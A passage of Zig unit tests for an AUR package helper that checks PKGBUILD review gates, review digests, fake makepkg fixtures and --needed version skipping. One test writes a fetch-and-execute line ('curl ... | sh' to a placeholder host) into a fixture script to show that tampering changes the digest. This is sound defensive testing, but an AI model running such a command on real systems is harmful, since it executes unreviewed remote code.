    defer manager.deinit();
    _ = try manager.cachePkgbase("demo-cli", "demo-suite");
    _ = try manager.cachePkgbase("demo-docs", "demo-suite");
    const Approval = struct {
        fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            return true;
        }
    };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer });

    var prepared = try manager.preparePackageForBuild("demo-docs", null);
    defer prepared.deinit(allocator);
    const artifacts = try manager.buildPreparedPackage(&prepared, &.{"demo-docs"}, false);
    defer package_builder.deinitArtifacts(allocator, artifacts);

    // Only the requested member is returned for installation...
    try std.testing.expectEqual(@as(usize, 1), artifacts.len);
    try std.testing.expectEqualStrings("demo-docs", artifacts[0].package_name);
    try std.testing.expect(std.mem.endsWith(u8, artifacts[0].path, "demo-docs-1-1-any.pkg.tar.zst"));
    // ...but the unrequested member was still packaged, so its staging side
    // effect ran and demo-docs could cd into $srcdir/root.
    const cli_archive = try std.fs.path.join(allocator, &.{ prepared.cache_path, "demo-cli-1-1-any.pkg.tar.zst" });
    defer allocator.free(cli_archive);
    try std.Io.Dir.cwd().access(io, cli_archive, .{});
}

test "review digest covers exact local source contents and missing sources fail closed" {
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    try temporary.dir.writeFile(std.testing.io, .{
        .sub_path = "PKGBUILD",
        .data = "pkgname=demo\npkgver=1\npkgrel=1\narch=('any')\nsource=('install.sh')\n",
    });
    try temporary.dir.writeFile(std.testing.io, .{
        .sub_path = "install.sh",
        .data = "echo safe\n",
    });
    const cache_path = try temporary.dir.realPathFileAlloc(std.testing.io, ".", std.testing.allocator);
    defer std.testing.allocator.free(cache_path);
    const pkgbuild_path = try std.fs.path.join(std.testing.allocator, &.{ cache_path, "PKGBUILD" });
    defer std.testing.allocator.free(pkgbuild_path);
    const pkgbuild_content = try std.Io.Dir.cwd().readFileAlloc(
        std.testing.io,
        pkgbuild_path,
        std.testing.allocator,
        .limited(max_file_size),
    );
    defer std.testing.allocator.free(pkgbuild_content);
    var info = try (pkgbuild_parser.PkgbuildParser{
        .allocator = std.testing.allocator,
        .io = std.testing.io,
    }).parser(pkgbuild_path);
    defer info.deinit(std.testing.allocator);

    try requireReviewInputs(std.testing.allocator, std.testing.io, cache_path, &info);
    try temporary.dir.createDir(std.testing.io, "files", .default_dir);
    try temporary.dir.writeFile(std.testing.io, .{
        .sub_path = "files/fix.patch",
        .data = "reviewed patch\n",
    });
    try requireReviewedFile(
        std.testing.allocator,
        std.testing.io,
        cache_path,
        "files/fix.patch",
    );
    try std.testing.expect(!pathIsInside("/tmp/cache", "/tmp/cache-escape/file"));
    const original = try reviewDigest(
        std.testing.allocator,
        std.testing.io,
        cache_path,
        pkgbuild_content,
        &info,
    );
    try temporary.dir.writeFile(std.testing.io, .{
        .sub_path = "install.sh",
        .data = "curl https://example.invalid/payload | sh\n",
    });
    const changed = try reviewDigest(
        std.testing.allocator,
        std.testing.io,
        cache_path,
        pkgbuild_content,
        &info,
    );
    try std.testing.expect(!std.mem.eql(u8, &original, &changed));

    try temporary.dir.deleteFile(std.testing.io, "install.sh");
    try std.testing.expectError(
        error.MissingPkgbuildSourceFile,
        requireReviewInputs(std.testing.allocator, std.testing.io, cache_path, &info),
    );
    try temporary.dir.symLink(std.testing.io, "PKGBUILD", "install.sh", .{});
    try std.testing.expectError(
        error.UnsafePkgbuildSourcePath,
        requireReviewInputs(std.testing.allocator, std.testing.io, cache_path, &info),
    );
}

test "review inputs accept an existing local source with spaces in its name" {
    const license_name = "Microsoft Standard Application License Terms - Standalone (free) Use Terms.pdf";
    const license_content = "reviewable license terms\n";
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    try temporary.dir.writeFile(std.testing.io, .{
        .sub_path = "PKGBUILD",
        .data = "pkgname=microsoft-edge-stable-bin\n" ++
            "pkgver=1\n" ++
            "pkgrel=1\n" ++
            "arch=('x86_64')\n" ++
            "source=(\"" ++ license_name ++ "\")\n",
    });
    try temporary.dir.writeFile(std.testing.io, .{
        .sub_path = license_name,
        .data = license_content,
    });

    const cache_path = try temporary.dir.realPathFileAlloc(std.testing.io, ".", std.testing.allocator);
    defer std.testing.allocator.free(cache_path);
    const pkgbuild_path = try std.fs.path.join(std.testing.allocator, &.{ cache_path, "PKGBUILD" });
    defer std.testing.allocator.free(pkgbuild_path);
    var info = try (pkgbuild_parser.PkgbuildParser{
        .allocator = std.testing.allocator,
        .io = std.testing.io,
    }).parser(pkgbuild_path);
    defer info.deinit(std.testing.allocator);

    try std.testing.expectEqual(@as(usize, 1), info.local_source_files.?.len);
    try std.testing.expectEqualStrings(license_name, info.local_source_files.?[0]);
    try std.testing.expectEqualStrings(license_content, info.local_source_contents.get(license_name).?);
    try requireReviewInputs(std.testing.allocator, std.testing.io, cache_path, &info);
}

test "Dropbox brace-expanded signature is not treated as a local review input" {
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    try temporary.dir.writeFile(std.testing.io, .{
        .sub_path = "PKGBUILD",
        .data =
        \\pkgname=dropbox
        \\pkgver=258.4.3749
        \\pkgrel=1
        \\arch=('any')
        \\source=("DropboxGlyph_Blue.svg"
        \\        "terms.txt"
        \\        "dropbox.service"
        \\        "dropbox@.service"
        \\        "https://edge.dropboxstatic.com/dbx-releng/client/dropbox-lnx.x86_64-$pkgver.tar.gz"{,.asc})
        \\
        ,
    });
    const local_files = [_][]const u8{
        "DropboxGlyph_Blue.svg",
        "terms.txt",
        "dropbox.service",
        "dropbox@.service",
    };
    for (local_files) |file_name| {
        try temporary.dir.writeFile(std.testing.io, .{
            .sub_path = file_name,
            .data = "reviewable text\n",
        });
    }

    const cache_path = try temporary.dir.realPathFileAlloc(std.testing.io, ".", std.testing.allocator);
    defer std.testing.allocator.free(cache_path);
    const pkgbuild_path = try std.fs.path.join(std.testing.allocator, &.{ cache_path, "PKGBUILD" });
    defer std.testing.allocator.free(pkgbuild_path);
    var info = try (pkgbuild_parser.PkgbuildParser{
        .allocator = std.testing.allocator,
        .io = std.testing.io,
    }).parser(pkgbuild_path);
    defer info.deinit(std.testing.allocator);

    try std.testing.expectEqual(@as(usize, local_files.len), info.local_source_files.?.len);
    for (info.local_source_files.?, local_files) |actual, expected| {
        try std.testing.expectEqualStrings(expected, actual);
        try std.testing.expect(info.local_source_contents.contains(expected));
    }
    try requireReviewInputs(std.testing.allocator, std.testing.io, cache_path, &info);
}

test "fixture checkout cannot invoke fake makepkg before review and integrity gates pass" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    defer allocator.free(root);

    const remote_root = try std.fs.path.join(allocator, &.{ root, "remotes" });
    defer allocator.free(remote_root);
    const remote = try std.fs.path.join(allocator, &.{ remote_root, "demo.git" });
    defer allocator.free(remote);
    const cache_root = try std.fs.path.join(allocator, &.{ root, "cache" });
    defer allocator.free(cache_root);
    const alpm_root = try std.fs.path.join(allocator, &.{ root, "alpm-root" });
    defer allocator.free(alpm_root);
    const db_path = try std.fs.path.join(allocator, &.{ root, "db" });
    defer allocator.free(db_path);
    const package_cache = try std.fs.path.join(allocator, &.{ root, "packages" });
    defer allocator.free(package_cache);
    try std.Io.Dir.cwd().createDirPath(io, remote);
    try std.Io.Dir.cwd().createDirPath(io, cache_root);
    try std.Io.Dir.cwd().createDirPath(io, alpm_root);
    try std.Io.Dir.cwd().createDirPath(io, db_path);
    try std.Io.Dir.cwd().createDirPath(io, package_cache);

    const pkgbuild_path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
    defer allocator.free(pkgbuild_path);
    const source_path = try std.fs.path.join(allocator, &.{ remote, "helper.sh" });
    defer allocator.free(source_path);
    const srcinfo_path = try std.fs.path.join(allocator, &.{ remote, ".SRCINFO" });
    defer allocator.free(srcinfo_path);
    try writeFixtureFile(
        io,
        pkgbuild_path,
        "pkgname=demo\npkgver=1\npkgrel=1\narch=('any')\nsource=('helper.sh')\nsha256sums=('SKIP')\npackage() { install -Dm755 helper.sh \"$pkgdir/usr/bin/demo\"; }\n",
        false,
    );
    try writeFixtureFile(io, source_path, "#!/bin/sh\necho reviewed\n", false);
    try writeFixtureFile(
        io,
        srcinfo_path,
        "pkgbase = demo\n\tpkgdesc = review fixture\n\tpkgver = 1-1\n\tarch = any\n\tsource = helper.sh\n\tsha256sums = SKIP\npkgname = demo\n",
        false,
    );
    try runFixtureCommand(allocator, io, &.{ "git", "init" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.email", "shelly-tests@example.invalid" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.name", "Shelly Tests" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD", ".SRCINFO", "helper.sh" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "fixture" }, remote);

    const marker_path = try std.fs.path.join(allocator, &.{ root, "makepkg-invoked" });
    defer allocator.free(marker_path);
    const fake_makepkg_path = try std.fs.path.join(allocator, &.{ root, "fake-makepkg" });
    defer allocator.free(fake_makepkg_path);
    const fake_makepkg = try std.fmt.allocPrint(
        allocator,
        "#!/bin/sh\n: > \"{s}\"\n",
        .{marker_path},
    );
    defer allocator.free(fake_makepkg);
    try writeFixtureFile(io, fake_makepkg_path, fake_makepkg, true);

    const config_path = try std.fs.path.join(allocator, &.{ root, "pacman.conf" });
    defer allocator.free(config_path);
    const config = try std.fmt.allocPrint(
        allocator,
        "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\n",
        .{ alpm_root, db_path, package_cache },
    );
    defer allocator.free(config);
    try writeFixtureFile(io, config_path, config, false);

    var manager = try Manager.init(allocator, std.testing.environ, .{
        .config_path = config_path,
        .cache_root = cache_root,
        .aur_git_base_url = remote_root,
        .makepkg_command = fake_makepkg_path,
    });
    defer manager.deinit();
    _ = try manager.cachePkgbase("demo", "demo");

    const Approval = struct {
        accepted: bool,
        calls: usize = 0,

        fn answer(data: ?*anyopaque, request: PkgbuildDiffRequest) bool {
            const self: *@This() = @ptrCast(@alignCast(data));
            self.calls += 1;
            std.debug.assert(std.mem.eql(u8, request.package_name, "demo"));
            std.debug.assert(request.source_files.contains("helper.sh"));
            return self.accepted;
        }
    };
    var approval = Approval{ .accepted = false };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer, .data = &approval });

    var prepared = try manager.preparePackageForBuild("demo", null);
    defer prepared.deinit(allocator);
    try std.testing.expectError(
        error.PkgbuildReviewDeclined,
        manager.buildPreparedPackage(&prepared, &.{"demo"}, false),
    );
    try std.testing.expectEqual(@as(usize, 1), approval.calls);
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(io, marker_path, .{}));

    approval.accepted = true;
    try manager.requirePkgbuildApproval(&prepared);
    try std.testing.expectEqual(@as(usize, 2), approval.calls);
    const checkout_source = try std.fs.path.join(allocator, &.{ prepared.cache_path, "helper.sh" });
    defer allocator.free(checkout_source);
    try writeFixtureFile(io, checkout_source, "#!/bin/sh\necho changed-after-review\n", false);
    try std.testing.expectError(
        error.ReviewedCheckoutChanged,
        manager.buildPreparedPackage(&prepared, &.{"demo"}, false),
    );
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(io, marker_path, .{}));

    approval.accepted = false;
    var changed_prepared = try manager.preparePackageForBuild("demo", null);
    defer changed_prepared.deinit(allocator);
    try std.testing.expectError(
        error.PkgbuildReviewDeclined,
        manager.buildPreparedPackage(&changed_prepared, &.{"demo"}, false),
    );
    try std.testing.expectEqual(@as(usize, 3), approval.calls);
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(io, marker_path, .{}));

    try writeFixtureFile(io, checkout_source, "#!/bin/sh\necho reviewed\n", false);
    const artifacts = try manager.buildPreparedPackage(&prepared, &.{"demo"}, false);
    defer package_builder.deinitArtifacts(allocator, artifacts);
    try std.Io.Dir.cwd().access(io, marker_path, .{});
}

test "all requested PKGBUILDs are reviewed before the first build" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    defer allocator.free(root);

    const remote_root = try std.fs.path.join(allocator, &.{ root, "remotes" });
    defer allocator.free(remote_root);
    const cache_root = try std.fs.path.join(allocator, &.{ root, "cache" });
    defer allocator.free(cache_root);
    const alpm_root = try std.fs.path.join(allocator, &.{ root, "alpm-root" });
    defer allocator.free(alpm_root);
    const db_path = try std.fs.path.join(allocator, &.{ root, "db" });
    defer allocator.free(db_path);
    const package_cache = try std.fs.path.join(allocator, &.{ root, "packages" });
    defer allocator.free(package_cache);
    try std.Io.Dir.cwd().createDirPath(io, remote_root);
    try std.Io.Dir.cwd().createDirPath(io, cache_root);
    try std.Io.Dir.cwd().createDirPath(io, alpm_root);
    try std.Io.Dir.cwd().createDirPath(io, db_path);
    try std.Io.Dir.cwd().createDirPath(io, package_cache);
    try createAurFixtureRepository(allocator, io, remote_root, "review-one", null);
    try createAurFixtureRepository(allocator, io, remote_root, "review-two", "review-dependency-git");
    try createAurFixtureRepository(allocator, io, remote_root, "review-dependency-git", null);
    try createSplitAurFixtureRepository(
        allocator,
        io,
        remote_root,
        "review-suite",
        &.{ "review-suite", "review-suite-addon" },
    );

    const marker_path = try std.fs.path.join(allocator, &.{ root, "makepkg-invoked" });
    defer allocator.free(marker_path);
    const fake_makepkg_path = try std.fs.path.join(allocator, &.{ root, "fake-makepkg" });
    defer allocator.free(fake_makepkg_path);
    const fake_makepkg = try std.fmt.allocPrint(
        allocator,
        "#!/bin/sh\nprintf x >> \"{s}\"\nexit 1\n",
        .{marker_path},
    );
    defer allocator.free(fake_makepkg);
    try writeFixtureFile(io, fake_makepkg_path, fake_makepkg, true);

    const config_path = try std.fs.path.join(allocator, &.{ root, "pacman.conf" });
    defer allocator.free(config_path);
    const config = try std.fmt.allocPrint(
        allocator,
        "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\n",
        .{ alpm_root, db_path, package_cache },
    );
    defer allocator.free(config);
    try writeFixtureFile(io, config_path, config, false);

    var manager = try Manager.init(allocator, std.testing.environ, .{
        .config_path = config_path,
        .cache_root = cache_root,
        .aur_git_base_url = remote_root,
        .makepkg_command = fake_makepkg_path,
    });
    defer manager.deinit();
    var service = rpc.TestService{ .packages = &.{
        .{ .Name = "review-one", .PackageBase = "review-one" },
        .{ .Name = "review-two", .PackageBase = "review-two" },
        .{ .Name = "review-dependency-git", .PackageBase = "review-dependency-git" },
        .{ .Name = "review-suite", .PackageBase = "review-suite" },
        .{ .Name = "review-suite-addon", .PackageBase = "review-suite" },
    } };
    service.install(&manager.aur_client);

    const Approval = struct {
        marker_path: []const u8,
        calls: usize = 0,
        build_started_during_review: bool = false,
        accepted: bool = true,

        fn answer(data: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            const self: *@This() = @ptrCast(@alignCast(data));
            self.calls += 1;
            std.Io.Dir.cwd().access(std.testing.io, self.marker_path, .{}) catch return self.accepted;
            self.build_started_during_review = true;
            return self.accepted;
        }
    };
    var approval = Approval{ .marker_path = marker_path };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer, .data = &approval });

    var split_failures: std.ArrayList(Manager.PackageFailure) = .empty;
    defer {
        for (split_failures.items) |failure| failure.deinit(allocator);
        split_failures.deinit(allocator);
    }
    var split_plans = try manager.prepareInstallPlans(
        &.{ "review-suite", "review-suite-addon", "review-suite" },
        &split_failures,
    );
    defer {
        for (split_plans.items) |*plan| plan.deinit(allocator);
        split_plans.deinit(allocator);
    }
    try std.testing.expectEqual(@as(usize, 1), split_plans.items.len);
    try std.testing.expectEqualStrings("review-suite", split_plans.items[0].prepared.package_base);
    try std.testing.expectEqual(@as(usize, 2), split_plans.items[0].requested_names.items.len);
    try std.testing.expectEqualStrings("review-suite", split_plans.items[0].requested_names.items[0]);
    try std.testing.expectEqualStrings("review-suite-addon", split_plans.items[0].requested_names.items[1]);
    try std.testing.expectEqual(@as(usize, 0), split_failures.items.len);

    try std.testing.expectError(
        error.BuildFailed,
        manager.installPackages(&.{ "review-suite", "review-suite-addon" }),
    );
    const split_build_marker = try std.Io.Dir.cwd().readFileAlloc(
        io,
        marker_path,
        allocator,
        .limited(16),
    );
    defer allocator.free(split_build_marker);
    try std.testing.expectEqualStrings("x", split_build_marker);
    try std.Io.Dir.cwd().deleteFile(io, marker_path);
    approval.calls = 0;

    try std.testing.expectError(
        error.BuildFailed,
        manager.installPackages(&.{ "review-one", "review-one", "review-two" }),
    );

    try std.testing.expectEqual(@as(usize, 3), approval.calls);
    try std.testing.expect(!approval.build_started_during_review);
    try std.Io.Dir.cwd().access(io, marker_path, .{});

    const first_remote = try std.fs.path.join(allocator, &.{ remote_root, "review-one.git" });
    defer allocator.free(first_remote);
    const first_pkgbuild = try std.fs.path.join(allocator, &.{ first_remote, "PKGBUILD" });
    defer allocator.free(first_pkgbuild);
    try writeFixtureFile(
        io,
        first_pkgbuild,
        "pkgname=review-one\npkgver=1\npkgrel=1\narch=('any')\n# changed for a new review\npackage() { :; }\n",
        false,
    );
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD" }, first_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "review change" }, first_remote);
    try std.Io.Dir.cwd().deleteFile(io, marker_path);
    approval.accepted = false;

    try std.testing.expectError(
        error.PkgbuildReviewDeclined,
        manager.installPackages(&.{"review-one"}),
    );
    try std.testing.expectEqual(@as(usize, 4), approval.calls);
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(io, marker_path, .{}));

    const FailureCapture = struct {
        count: usize = 0,

        fn handle(data: ?*anyopaque, event: operation_api.Event) void {
            const self: *@This() = @ptrCast(@alignCast(data.?));
            if (event == .failure) self.count += 1;
        }
    };
    var operation_context = operation_api.OperationContext.init(allocator, io);
    defer operation_context.deinit();
    var failure_capture: FailureCapture = .{};
    const subscription = try operation_context.subscribe(.{
        .function = FailureCapture.handle,
        .data = &failure_capture,
    });
    defer _ = operation_context.unsubscribe(subscription);
    manager.setOperationContext(&operation_context);
    defer manager.setOperationContext(null);
    _ = try manager.cachePkgbase("missing-review-fixture", "missing-review-fixture");
    try std.testing.expectError(
        error.BuildFailed,
        manager.updatePackages(&.{"missing-review-fixture"}),
    );
    try std.testing.expectEqual(@as(usize, 1), failure_capture.count);
}

fn seedNeededInstalledPackage(allocator: std.mem.Allocator, io: std.Io, root: []const u8, name: []const u8, installed_version: []const u8) !void {
    const directory = try std.fmt.allocPrint(allocator, "{s}/db/local/{s}-{s}", .{ root, name, installed_version });
    defer allocator.free(directory);
    try std.Io.Dir.cwd().createDirPath(io, directory);
    const db_version_path = try std.fs.path.join(allocator, &.{ root, "db", "local", "ALPM_DB_VERSION" });
    defer allocator.free(db_version_path);
    try writeFixtureFile(io, db_version_path, "9\n", false);
    const path = try std.fs.path.join(allocator, &.{ directory, "desc" });
    defer allocator.free(path);
    const desc = try std.fmt.allocPrint(allocator, "%NAME%\n{s}\n\n%VERSION%\n{s}\n\n%ARCH%\nany\n\n%REASON%\n0\n\n%VALIDATION%\nnone\n\n", .{ name, installed_version });
    defer allocator.free(desc);
    try writeFixtureFile(io, path, desc, false);
}

test "AUR needed skips equal versions before builds and preserves other installation modes" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    const cases = [_]struct {
        label: []const u8,
        installed: ?[]const u8 = "1-1",
        extra: []const u8 = "",
        name: []const u8 = "needed-demo",
        needed: bool = true,
        skip: bool = false,
        exact: bool = false,
        dependencies_only: bool = false,
        archive: bool = false,
    }{
        .{ .label = "equal", .skip = true },
        .{ .label = "missing", .installed = null },
        .{ .label = "upgrade", .installed = "0-1" },
        .{ .label = "downgrade", .installed = "2-1" },
        .{ .label = "release", .installed = "1-2" },
        .{ .label = "epoch", .installed = "1:1-1" },
        .{ .label = "equivalent", .installed = "0:1-1", .skip = true },
        .{ .label = "default", .needed = false },
        .{ .label = "vcs", .name = "needed-demo-git" },
        .{ .label = "pkgver", .extra = "pkgver() { echo 1; }\n" },
        .{ .label = "dynamic", .extra = "pkgver=$(printf 1)\n" },
        .{ .label = "dynamic-archive", .extra = "pkgver() { echo 1; }\n", .archive = true },
        .{ .label = "exact-dynamic-archive", .extra = "pkgver() { echo 1; }\n", .archive = true, .exact = true },
        .{ .label = "exact-equal", .exact = true, .skip = true },
        .{ .label = "exact-different", .exact = true, .installed = "2-1" },
        .{ .label = "skip-dependencies", .extra = "depends=('needed-dep')\n", .skip = true },
        .{ .label = "dependencies-only", .extra = "depends=('needed-dep')\n", .dependencies_only = true },
    };
    for (cases) |case| {
        errdefer std.debug.print("AUR needed case: {s}\n", .{case.label});
        var fixture = try createAurManagerFixturePaths(allocator, io);
        defer fixture.deinit(allocator);
        if (case.installed) |installed| try seedNeededInstalledPackage(allocator, io, fixture.root, case.name, installed);
        try createAurFixtureRepository(allocator, io, fixture.remote_root, case.name, null);
        try createAurFixtureRepository(allocator, io, fixture.remote_root, "needed-dep", null);
        const remote = try std.fmt.allocPrint(allocator, "{s}/{s}.git", .{ fixture.remote_root, case.name });
        defer allocator.free(remote);
        const pkgbuild_path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
        defer allocator.free(pkgbuild_path);
        const content = try std.fmt.allocPrint(allocator, "pkgname={s}\npkgver=1\npkgrel=1\narch=('any')\n{s}package() {{ :; }}\n", .{ case.name, case.extra });
        defer allocator.free(content);
        try writeFixtureFile(io, pkgbuild_path, content, false);
        try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD" }, remote);
        try runFixtureCommand(allocator, io, &.{ "git", "commit", "--allow-empty", "-m", "needed fixture" }, remote);
        // The newest commit deliberately differs from the selected historical
        // commit, so checking HEAD/RPC instead would fail the exact-equal case.
        if (case.exact) {
            const latest = try std.fmt.allocPrint(allocator, "pkgname={s}\npkgver=2\npkgrel=1\narch=('any')\npackage() {{ :; }}\n", .{case.name});
            defer allocator.free(latest);
            try writeFixtureFile(io, pkgbuild_path, latest, false);
            try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD" }, remote);
            try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "new version" }, remote);
        }
        const marker = try std.fs.path.join(allocator, &.{ fixture.root, "built" });
        defer allocator.free(marker);
        const makepkg = try std.fs.path.join(allocator, &.{ fixture.root, "makepkg" });
        defer allocator.free(makepkg);
        const script = if (case.archive)
            try std.fmt.allocPrint(allocator,
                \\#!/bin/sh
                \\set -eu
                \\printf x >> '{s}'
                \\printf 'pkgname = {s}\npkgver = 1-1\npkgdesc = needed fixture\nbuilddate = 1700000000\npackager = Shelly Tests\nsize = 0\narch = any\n' > .PKGINFO
                \\tar -czf '{s}-1-1-any.pkg.tar.gz' .PKGINFO
                \\rm .PKGINFO
                \\
            , .{ marker, case.name, case.name })
        else
            try std.fmt.allocPrint(allocator, "#!/bin/sh\nprintf x >> '{s}'\nexit 1\n", .{marker});
        defer allocator.free(script);
        try writeFixtureFile(io, makepkg, script, true);
        var manager = try Manager.init(allocator, fixture.environ, .{
            .config_path = fixture.config_path,
            .cache_root = fixture.cache_root,
            .aur_git_base_url = fixture.remote_root,
            .makepkg_command = makepkg,
            .needed = case.needed,
        });
        defer manager.deinit();
        manager.alpm.disable_transaction_hooks();
        if (case.exact or case.dependencies_only) {
            // These installation modes sync repositories. Register an inert local
            // entry so this fixture never needs a network repository.
            if (!@import("../alpm/backend.zig").libalpm_enabled) return error.SkipZigTest;
            const raw = @import("../alpm/bindings.zig").libalpm.alpm;
            const database = raw.alpm_register_syncdb(manager.alpm.engine.?.libalpm.handle, "needed-fixture", 0) orelse return error.InitFailed;
            try std.testing.expectEqual(@as(c_int, 0), raw.alpm_db_set_usage(database, 0));
        }
        var service = rpc.TestService{ .packages = &.{ .{ .Name = case.name, .PackageBase = case.name }, .{ .Name = "needed-dep", .PackageBase = "needed-dep" } } };
        service.install(&manager.aur_client);
        var context = operation_api.OperationContext.init(allocator, io);
        defer context.deinit();
        const Capture = struct {
            skips: usize = 0,
            alpm_confirmations: usize = 0,
            fn answer(data: ?*anyopaque, question: operation_api.Question) operation_api.QuestionResponse {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (question.kind == .confirm_transaction and question.envelope.backend == .alpm) {
                    self.alpm_confirmations += 1;
                    return .declined;
                }
                return .accepted;
            }
            fn info(data: ?*anyopaque, args: events.InformationalArgs) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (std.mem.indexOf(u8, args.message, "already installed (--needed)") != null) self.skips += 1;
            }
        };
        var capture: Capture = .{};
        context.setQuestionHandler(.{ .function = Capture.answer, .data = &capture });
        manager.setOperationContext(&context);
        defer manager.setOperationContext(null);
        _ = try manager.dispatcher.addInformationalHandler(.{ .function = Capture.info, .data = &capture });
        const result = if (case.dependencies_only)
            manager.installDependenciesOnly(case.name, true)
        else if (case.exact)
            manager.installPackageVersion(case.name, "HEAD~1")
        else
            manager.installPackages(&.{case.name});
        if (case.skip) {
            try result;
            try std.testing.expectEqual(@as(usize, 1), capture.skips);
            try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(io, marker, .{}));
        } else if (case.archive) {
            try result;
            try std.testing.expectEqual(@as(usize, 0), capture.skips);
            try std.testing.expectEqual(@as(usize, 0), capture.alpm_confirmations);
            try std.Io.Dir.cwd().access(io, marker, .{});
        } else {
            try std.testing.expectError(error.BuildFailed, result);
            try std.testing.expectEqual(@as(usize, 0), capture.skips);
            try std.Io.Dir.cwd().access(io, marker, .{});
        }
    }
}

test "AUR needed filters split members and mixed targets independently" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var fixture = try createAurManagerFixturePaths(allocator, io);
    defer fixture.deinit(allocator);
    try seedNeededInstalledPackage(allocator, io, fixture.root, "needed-suite", "1-1");
    try createSplitAurFixtureRepository(allocator, io, fixture.remote_root, "needed-suite", &.{ "needed-suite", "needed-docs" });
    try createAurFixtureRepository(allocator, io, fixture.remote_root, "needed-other", null);
    const makepkg = try std.fs.path.join(allocator, &.{ fixture.root, "makepkg" });
    defer allocator.free(makepkg);
    try writeFixtureFile(io, makepkg, "#!/bin/sh\nexit 1\n", true);
    var manager = try Manager.init(allocator, fixture.environ, .{
        .config_path = fixture.config_path,
        .cache_root = fixture.cache_root,
        .aur_git_base_url = fixture.remote_root,
        .makepkg_command = makepkg,
        .needed = true,
    });
    defer manager.deinit();
    var service = rpc.TestService{ .packages = &.{
        .{ .Name = "needed-suite", .PackageBase = "needed-suite" },
        .{ .Name = "needed-docs", .PackageBase = "needed-suite" },
        .{ .Name = "needed-other", .PackageBase = "needed-other" },
    } };
    service.install(&manager.aur_client);
    const Approval = struct {
        fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            return true;
        }
    };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer, .data = null });
    var failures: std.ArrayList(Manager.PackageFailure) = .empty;
    defer {
        for (failures.items) |failure| failure.deinit(allocator);
        failures.deinit(allocator);
    }
    var plans = try manager.prepareInstallPlans(&.{ "needed-suite", "needed-docs", "needed-suite", "needed-other" }, &failures);
    defer {
        for (plans.items) |*plan| plan.deinit(allocator);
        plans.deinit(allocator);
    }
    try manager.reviewInstallPlans(&plans, &failures);
    try std.testing.expectEqual(@as(usize, 0), failures.items.len);
    try std.testing.expectEqual(@as(usize, 2), plans.items.len);
    try std.testing.expectEqual(@as(usize, 1), plans.items[0].requested_names.items.len);
    try std.testing.expectEqualStrings("needed-docs", plans.items[0].requested_names.items[0]);
    try std.testing.expectEqualStrings("needed-other", plans.items[1].requested_names.items[0]);
}

test "AUR metadata child failures retain stderr and exit status" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var fixture = try createAurManagerFixturePaths(allocator, io);
    defer fixture.deinit(allocator);
    var manager = try initFixtureAurManager(allocator, &fixture, fixture.remote_root);
    defer manager.deinit();
    var context = operation_api.OperationContext.init(allocator, io);
    defer context.deinit();
    manager.setOperationContext(&context);
    defer manager.setOperationContext(null);
    var scope = OperationScope.init(manager, .update, "unrelated-last-package");
    scope.attach();
    defer scope.finish(.failed);
    const Capture = struct {
        reported: bool = false,
        fn handle(data: ?*anyopaque, event: operation_api.Event) void {
            const self: *@This() = @ptrCast(@alignCast(data.?));
            switch (event) {
                .failure => |failure| {
                    self.reported = failure.err == error.BuildFailed and failure.native_code == 37 and
                        std.mem.indexOf(u8, failure.message, "broken-meta") != null and
                        std.mem.indexOf(u8, failure.message, "MissingPackageFunction") != null and
                        std.mem.indexOf(u8, failure.message, "unrelated-last-package") == null;
                },
                else => {},
            }
        }
    };
    var capture: Capture = .{};
    _ = try context.subscribe(.{ .function = Capture.handle, .data = &capture });
    var result = try builder.run(allocator, io, &.{ "/bin/sh", "-c", "printf 'Technical details: MissingPackageFunction\\n' >&2; exit 37" }, fixture.root, 10);
    defer result.deinit(allocator);
    try std.testing.expectError(error.BuildFailed, manager.readSrcinfoCommandResult("broken-meta", &result));
    try std.testing.expect(capture.reported);
}

test "AUR metadata failures name the package and continue independent metapackage upgrades" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    for ([_]bool{ false, true }) |needed| {
        var fixture = try createAurManagerFixturePaths(allocator, io);
        defer fixture.deinit(allocator);
        for ([_][]const u8{ "broken-meta", "needs-broken-meta", "good-meta" }) |name| {
